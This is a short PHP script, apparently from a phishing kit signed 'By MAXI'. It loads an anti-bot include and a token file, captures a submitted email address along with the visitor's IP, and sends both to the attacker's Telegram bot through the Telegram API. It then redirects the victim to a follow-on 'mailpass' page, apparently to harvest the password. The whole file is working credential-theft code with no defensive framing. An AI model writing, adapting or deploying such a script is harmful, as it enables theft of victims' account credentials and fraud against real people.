<?php

include "antibots.php";
include "token.php";


$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");

if(isset($_POST['sub'])){
	$message .= '

Code email  =  '.$_POST['email'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=../mailpass.html");
    exit();
}



?>